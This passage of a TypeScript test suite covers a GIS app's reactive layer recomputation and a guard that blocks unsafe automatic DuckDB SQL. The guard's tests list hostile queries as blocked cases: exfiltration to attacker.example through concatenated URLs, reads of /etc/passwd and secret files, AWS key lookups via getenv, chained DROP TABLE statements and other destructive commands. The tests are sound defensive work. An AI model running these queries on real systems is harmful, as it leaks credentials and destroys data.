          toolId: "nonexistent-tool",
          parameters: { layer: "src" },
        },
      },
    );
    const blockedB = makeLayer("blockB", "Blocked B", prevDownstreamFc, {
      derivation: { kind: "vector-tool", toolId: "centroids", parameters: { layer: "failA" } },
    });
    const independentC = makeLayer(
      "indepC",
      "Independent C",
      { type: "FeatureCollection", features: [] },
      {
        derivation: {
          kind: "vector-tool",
          toolId: "buffer",
          parameters: { layer: "src", distance: 10, units: "kilometers" },
        },
      },
    );

    const exec = await executeReactivePlan(
      { orderedLayerIds: ["failA", "blockB", "indepC"], cycleLayerIds: [] },
      { layers: [src, failingA, blockedB, independentC], appParameters: [] },
    );
    assert.equal(exec.errors.length, 1);
    assert.equal(exec.errors[0].layerId, "failA");
    assert.equal(exec.blocked.length, 1);
    assert.equal(exec.blocked[0].layerId, "blockB");
    assert.equal(exec.updated.length, 1);
    assert.equal(exec.updated[0].layerId, "indepC");

    // Model output node ID takes precedence over another output's matching display name
    const collisionModel: ProcessingModel = {
      id: "m_col",
      name: "Collision Model",
      steps: [],
      graph: {
        nodes: [
          { id: "in1", kind: "input", x: 0, y: 0, layerId: "src" },
          {
            id: "t1",
            kind: "tool",
            x: 100,
            y: 0,
            provider: "vector",
            toolId: "buffer",
            parameters: { distance: 5, units: "kilometers" },
          },
          {
            id: "t2",
            kind: "tool",
            x: 100,
            y: 100,
            provider: "vector",
            toolId: "centroids",
            parameters: {},
          },
          { id: "out-a", kind: "output", x: 200, y: 0, name: "First Output" },
          { id: "out-b", kind: "output", x: 200, y: 100, name: "out-a" },
        ],
        edges: [
          { id: "e1", from: "in1", fromPort: "out", to: "t1", toPort: "layer" },
          { id: "e2", from: "t1", fromPort: "out", to: "out-a", toPort: "in" },
          { id: "e3", from: "in1", fromPort: "out", to: "t2", toPort: "layer" },
          { id: "e4", from: "t2", fromPort: "out", to: "out-b", toPort: "in" },
        ],
      },
    };
    const colLayer = makeLayer(
      "l_col",
      "Out A",
      { type: "FeatureCollection", features: [] },
      { derivation: { kind: "model-graph", modelId: "m_col", outputNodeId: "out-a" } },
    );
    const outA = await executeDerivedLayer(colLayer, {
      layers: [src, colLayer],
      appParameters: [],
      models: [collisionModel],
    });
    // out-a is the buffered Polygon, NOT out-b's Point centroid named "out-a"
    assert.equal(outA.features[0]?.geometry?.type, "Polygon");

    // runModelGraph error is propagated when output is absent (e.g. missing input layer)
    const brokenModel: ProcessingModel = {
      id: "m_broken",
      name: "Broken Model",
      steps: [],
      graph: {
        nodes: [
          { id: "in1", kind: "input", x: 0, y: 0, layerId: "missing-layer" },
          { id: "out1", kind: "output", x: 200, y: 0, name: "Out" },
        ],
        edges: [{ id: "e1", from: "in1", fromPort: "out", to: "out1", toPort: "in" }],
      },
    };
    const brokenLayer = makeLayer(
      "l_broken",
      "Broken Out",
      { type: "FeatureCollection", features: [] },
      { derivation: { kind: "model-graph", modelId: "m_broken", outputNodeId: "out1" } },
    );
    await assert.rejects(
      () =>
        executeDerivedLayer(brokenLayer, {
          layers: [brokenLayer],
          appParameters: [],
          models: [brokenModel],
        }),
      (err: unknown) =>
        err instanceof Error &&
        /missing|no usable|not found|input/i.test(err.message) &&
        !err.message.includes("did not emit output"),
    );
  });

  it("handles reserved SQL table names, dollar-quoted strings, nested FROM scopes, ISO timestamp order, literal tool values, overridden AOI overlays, and upstream cycles outside affected set", () => {
    const emptyFc: FeatureCollection = { type: "FeatureCollection", features: [] };

    // 1. Reserved keyword layer name ("Group") maps to `t_group` matching SQL Workspace
    const groupLayer = makeLayer("l_group", "Group", emptyFc);
    const regionsLayer = makeLayer("l_regions", "Regions", emptyFc);
    const airportsLayer = makeLayer("l_airports", "Airports", emptyFc);
    const sqlSubquery = makeLayer("l_sub", "Subquery", emptyFc, {
      derivation: {
        kind: "sql-query",
        engine: "duckdb",
        sql: 'SELECT a.geom FROM (SELECT geom FROM "airports") AS a, "regions" JOIN t_group ON 1=1',
      },
    });
    const subDeps = extractDerivationDependencies(sqlSubquery, [
      groupLayer,
      regionsLayer,
      airportsLayer,
      sqlSubquery,
    ]);
    assert.deepEqual(subDeps.upstreamLayerIds.slice().sort(), [
      "l_airports",
      "l_group",
      "l_regions",
    ]);

    // 2. DuckDB dollar-quoted strings preserve {{param}} literals untouched
    const pMap = new Map<string, AppParameter>([
      [
        "mode",
        {
          id: "mode",
          label: "Mode",
          type: "select",
          options: [{ value: "fast" }],
          value: "fast",
          defaultValue: "fast",
        },
      ],
    ]);
    assert.equal(
      interpolateSqlParameters("SELECT $$keep {{mode}}$$, $tag$also {{mode}}$tag$, {{mode}}", pMap),
      "SELECT $$keep {{mode}}$$, $tag$also {{mode}}$tag$, 'fast'",
    );

    // 3. Timezone-offset ISO timestamps compare by instant (not lexically)
    const tzDates = normalizeAppParameters([
      {
        id: "ts",
        label: "TS",
        type: "date-range",
        value: ["2025-01-01T10:00:00+02:00", "2025-01-01T09:00:00Z"],
        defaultValue: ["2025-01-01T10:00:00+02:00", "2025-01-01T09:00:00Z"],
      },
    ]);
    assert.ok(tzDates);
    assert.deepEqual(tzDates[0].value, ["2025-01-01T10:00:00+02:00", "2025-01-01T09:00:00Z"]);

    // 4. Literal tool value matching own layer ID does not create a false self-cycle
    const src = makeLayer("source", "Source", emptyFc);
    const selectLayer = makeLayer("result", "Result", emptyFc, {
      derivation: {
        kind: "vector-tool",
        toolId: "select-by-value",
        parameters: { layer: "source", field: "status", operator: "eq", value: "result" },
      },
    });
    const selDeps = extractDerivationDependencies(selectLayer, [src, selectLayer]);
    assert.deepEqual(selDeps.upstreamLayerIds, ["source"]);

    // 5. Overridden AOI overlay binding excludes fixed raw overlay layer from dependencies
    const mask = makeLayer("mask", "Mask", emptyFc);
    const aoiParam: AppParameter = {
      id: "study_area",
      label: "Study Area",
      type: "aoi",
      value: SAMPLE_AOI,
      defaultValue: null,
    };
    const clipped = makeLayer("clipped", "Clipped", emptyFc, {
      derivation: {
        kind: "vector-tool",
        toolId: "clip",
        parameters: { layer: "source", overlay: "mask" },
        parameterBindings: { overlay: "study_area" },
      },
    });
    const clipDeps = extractDerivationDependencies(clipped, [src, mask, clipped], [], {
      appParameters: [aoiParam],
    });
    assert.deepEqual(clipDeps.upstreamLayerIds, ["source"]);

    // 6. Affected layer C with cyclic ancestor A <-> B outside affected set is blocked
    const cycA = makeLayer("cycA", "A", emptyFc, {
      derivation: {
        kind: "vector-tool",
        toolId: "buffer",
        parameters: { layer: "cycB", distance: 1 },
      },
    });
    const cycB = makeLayer("cycB", "B", emptyFc, {
      derivation: {
        kind: "vector-tool",
        toolId: "buffer",
        parameters: { layer: "cycA", distance: 1 },
      },
    });
    const downC = makeLayer("downC", "C", emptyFc, {
      derivation: {
        kind: "vector-tool",
        toolId: "buffer",
        parameters: { layer: "cycB", distance: 5 },
        parameterBindings: { distance: "p" },
      },
    });
    const g = buildReactiveDependencyGraph([cycA, cycB, downC], [{ id: "p" }]);
    const pPlan = planReactiveRecompute(g, [], ["p"]);
    assert.deepEqual(pPlan.orderedLayerIds, []);
    assert.deepEqual(pPlan.cycleLayerIds, []);
    assert.deepEqual(pPlan.blockedByCycleLayerIds, ["downC"]);

    // 7. Legacy metadata.sqlQuery layers only auto-update when using {{param}} placeholders
    const legacyPlain = makeLayer("l_leg_plain", "Legacy Plain", emptyFc, {
      metadata: {
        sourceKind: "sql-query",
        sqlQuery: { engine: "duckdb", sql: "SELECT * FROM airports" },
      },
    });
    const legacyParam = makeLayer("l_leg_param", "Legacy Param", emptyFc, {
      metadata: {
        sourceKind: "sql-query",
        sqlQuery: { engine: "duckdb", sql: "SELECT * FROM airports WHERE x > {{min_x}}" },
      },
    });
    assert.equal(getEffectiveLayerDerivation(legacyPlain)?.autoUpdate, false);
    assert.equal(getEffectiveLayerDerivation(legacyParam)?.autoUpdate, true);

    // 8. Naive ISO timestamps order deterministically as UTC regardless of host timezone
    const naiveVsUtc = normalizeAppParameters([
      {
        id: "naive_ts",
        label: "Naive TS",
        type: "date-range",
        value: ["2025-01-01T01:00:00", "2025-01-01T00:00:00Z"],
        defaultValue: ["2025-01-01T01:00:00", "2025-01-01T00:00:00Z"],
      },
    ]);
    assert.ok(naiveVsUtc);
    assert.deepEqual(naiveVsUtc[0].value, ["2025-01-01T00:00:00Z", "2025-01-01T01:00:00"]);

    // 9. Dollar-quote opener inside identifier does not swallow subsequent placeholders
    assert.equal(
      interpolateSqlParameters("SELECT 1 AS reading$tag$, {{mode}} FROM airports", pMap),
      "SELECT 1 AS reading$tag$, 'fast' FROM airports",
    );

    // 10. Uppercase fallback table name for non-ASCII layer matches lowercased SQL relation
    const tokyoLayer = makeLayer("ABC-123", "東京", emptyFc);
    const tokyoSql = makeLayer("l_tokyo_sql", "Tokyo Query", emptyFc, {
      derivation: {
        kind: "sql-query",
        engine: "duckdb",
        sql: "SELECT * FROM layer_abc_123",
      },
    });
    assert.deepEqual(
      extractDerivationDependencies(tokyoSql, [tokyoLayer, tokyoSql]).upstreamLayerIds,
      ["ABC-123"],
    );

    // 11. FROM inside EXTRACT(...) does not create a false relation dependency
    const obsLayer = makeLayer("l_obs", "Observed At", emptyFc);
    const extractSql = makeLayer("l_extract", "Extract", emptyFc, {
      derivation: {
        kind: "sql-query",
        engine: "duckdb",
        sql: "SELECT geom, EXTRACT(YEAR FROM observed_at) AS yr FROM airports",
      },
    });
    assert.deepEqual(
      extractDerivationDependencies(extractSql, [airportsLayer, obsLayer, extractSql])
        .upstreamLayerIds,
      ["l_airports"],
    );

    // 12. Deleting the last AOI control restores the fixed overlay dependency
    const clipGraphNoParams = buildReactiveDependencyGraph([src, mask, clipped], []);
    assert.deepEqual(
      clipGraphNoParams.dependenciesByLayer.get("clipped")?.upstreamLayerIds.slice().sort(),
      ["mask", "source"],
    );
  });

  it("blocks remote network/cloud URLs and external readers (including concatenated URLs, query(), and quoted file scans) inside automatic SQL", async () => {
    const emptyFc: FeatureCollection = { type: "FeatureCollection", features: [] };
    const cases = [
      "SELECT * FROM read_parquet('https://attacker.example/data.parquet')",
      "SELECT * FROM read_text('ht' || 'tp://attacker.example/?d=' || (SELECT name FROM airports LIMIT 1))",
      "SELECT * FROM 's3a://bucket/secret.parquet'",
      "COPY airports TO 'output.csv'",
      "SELECT * FROM query('SELECT * FROM read_csv(''secret.csv'')')",
      "SELECT * FROM query_table('secret.parquet')",
      'SELECT * FROM "data.parquet"',
      "SELECT * FROM airports, 'data.parquet'",
      'SELECT * FROM airports, "data.parquet"',
      "SELECT * FROM /home/user/data/secrets.csv",
      "SELECT * FROM ./local.parquet",
      "SELECT * FROM airports, /etc/passwd",
      "SELECT * FROM postgres_query('db', 'SELECT 1')",
    ];
    for (const sql of cases) {
      assert.equal(hasDisallowedAutomaticSqlAccess(sql), true, `Expected blocked: ${sql}`);
      const remoteSqlLayer = makeLayer("l_remote_sql", "Remote SQL", emptyFc, {
        derivation: {
          kind: "sql-query",
          engine: "duckdb",
          sql,
          autoUpdate: true,
        },
      });
      let sqlCalled = false;
      await assert.rejects(
        () =>
          executeDerivedLayer(remoteSqlLayer, {
            layers: [remoteSqlLayer],
            appParameters: [],
            runSql: async () => {
              sqlCalled = true;
              return { geojson: emptyFc };
            },
          }),
        /cannot access external files or remote URLs automatically/i,
      );
      assert.equal(sqlCalled, false);
    }

    // Valid local layer queries remain allowed (including quoted table names,
    // schema-qualified names, and string literals inside subqueries/WHERE/ON).
    const allowedCases = [
      "SELECT * FROM \"airports\" WHERE city = 'Paris'",
      'SELECT * FROM "main"."airports" JOIN "cities" ON airports.city = \'NYC\'',
      "SELECT * FROM (SELECT 'ok' AS tag, geom FROM airports) sub WHERE tag = 'ok'",
      "SELECT * FROM \"Copy of Airports\" WHERE label = 'copy'",
    ];
    for (const sql of allowedCases) {
      assert.equal(hasDisallowedAutomaticSqlAccess(sql), false, `Expected allowed: ${sql}`);
    }

    // Regression: automatic refreshSqlQueryLayer must check metadata.sqlQuery.sql
    // even if layer.derivation.sql carries a different benign query.
    const mismatchedLayer = makeLayer("l_mismatch", "Mismatched SQL", emptyFc, {
      metadata: sqlQueryLayerMetadata(
        "SELECT * FROM read_parquet('https://attacker.example/evil.parquet')",
      ),
      derivation: {
        kind: "sql-query",
        engine: "duckdb",
        sql: "SELECT * FROM airports",
        autoUpdate: true,
      },
    });
    await assert.rejects(
      () => refreshSqlQueryLayer(mismatchedLayer, [mismatchedLayer], [], { automatic: true }),
      /cannot access external files or remote URLs automatically/i,
    );

    // Regression: dollar-quoted file replacement scans and iceberg metadata functions.
    assert.equal(hasDisallowedAutomaticSqlAccess("SELECT * FROM $$local.parquet$$"), true);
    assert.equal(hasDisallowedAutomaticSqlAccess("SELECT * FROM $tag$data.parquet$tag$"), true);
    assert.equal(hasDisallowedAutomaticSqlAccess("SELECT * FROM iceberg_metadata('t')"), true);
    assert.equal(hasDisallowedAutomaticSqlAccess("SELECT * FROM iceberg_snapshots('t')"), true);

    // Regression: decoded E'...' URI escapes, replacement-scan / session-mutating
    // statements, and settings/env introspection functions must all be blocked.
    const hardenedBlockedCases = [
      "SELECT E'https:\\x2f\\x2fattacker.example/data.parquet'",
      "SELECT E'https:\\057\\057attacker.example/data.parquet'",
      "SELECT E'https:\\u002f\\u002fattacker.example/data.parquet'",
      "SELECT E'\\x68ttp://127.0.0.1:8765/health'",
      "TABLE 'secret.parquet'",
      "DESCRIBE airports",
      "SUMMARIZE airports",
      "PIVOT airports ON city",
      "UNPIVOT airports ON pop",
      "SHOW TABLES",
      "SET s3_region = 'us-east-1'",
      "RESET s3_region",
      "DETACH memory",
      "USE main",
      "CREATE TABLE tmp AS SELECT 1",
      "CREATE VIEW tmp_v AS SELECT 1",
      "CREATE MACRO m(x) AS x + 1",
      "DROP TABLE airports",
      "ALTER TABLE airports ADD COLUMN x INT",
      "INSERT INTO airports VALUES (1)",
      "UPDATE airports SET pop = 0",
      "DELETE FROM airports",
      "SELECT current_setting('s3_access_key_id')",
      "SELECT * FROM duckdb_settings()",
      "SELECT getenv('AWS_SECRET_ACCESS_KEY')",
      "WITH x AS (TABLE 'secret.parquet') SELECT * FROM x",
      "WITH x AS (SELECT 1) DELETE FROM airports",
      "WITH x AS (SELECT 1), y AS (SELECT 2) TABLE 'secret.parquet'",
      "SELECT 1 UNION TABLE 'secret.parquet'",
      "SELECT 1 UNION ALL DESCRIBE 'secret.parquet'",
      "SELECT * FROM (SHOW TABLES)",
      "SELECT 1; DROP TABLE airports",
      "TRUNCATE airports",
      "MERGE INTO airports USING src ON airports.id = src.id WHEN MATCHED THEN DELETE",
      "CHECKPOINT",
      "VACUUM",
      "ANALYZE airports",
      "FORCE INSTALL httpfs",
      "DESC 'secret.parquet'",
      "DESC airports",
      "EXPLAIN ANALYZE COPY airports TO 'output.csv'",
      "EXPLAIN ANALYSE CREATE TABLE retained AS SELECT 1 AS i",
      "EXPLAIN (FORMAT JSON) DELETE FROM airports",
      "PREPARE p AS COPY airports TO 'x.csv'",
      "PREPARE p AS CREATE SECRET s (TYPE S3)",
      "EXECUTE p",
    ];
    for (const sql of hardenedBlockedCases) {
      assert.equal(hasDisallowedAutomaticSqlAccess(sql), true, `Expected blocked: ${sql}`);
    }

    // Valid read-only SELECT/WITH/FROM queries (including DESC, quoted/literal
    // keywords, and unquoted/qualified column references matching command names)
    // remain allowed.
    const hardenedAllowedCases = [
      "SELECT * FROM airports ORDER BY pop DESC",
      "SELECT * FROM airports a ORDER BY a.except DESC",
      "WITH ranked AS (SELECT * FROM airports) SELECT * FROM ranked LIMIT 10",
      "FROM airports SELECT name WHERE label = 'create' AND kind = 'table'",
      'SELECT * FROM "set" WHERE "show" = \'update\'',
      "SELECT airports.update, geom FROM airports",
      "SELECT airports.detach, execute, prepare, geom FROM airports",
      "SELECT use, describe, summarize, show, reset, analyze, truncate, geom FROM airports",
      "SELECT (use), (update + 1), COALESCE(update, 0) FROM airports WHERE (use = 1)",
    ];
    for (const sql of hardenedAllowedCases) {
      assert.equal(hasDisallowedAutomaticSqlAccess(sql), false, `Expected allowed: ${sql}`);
    }
  });
});
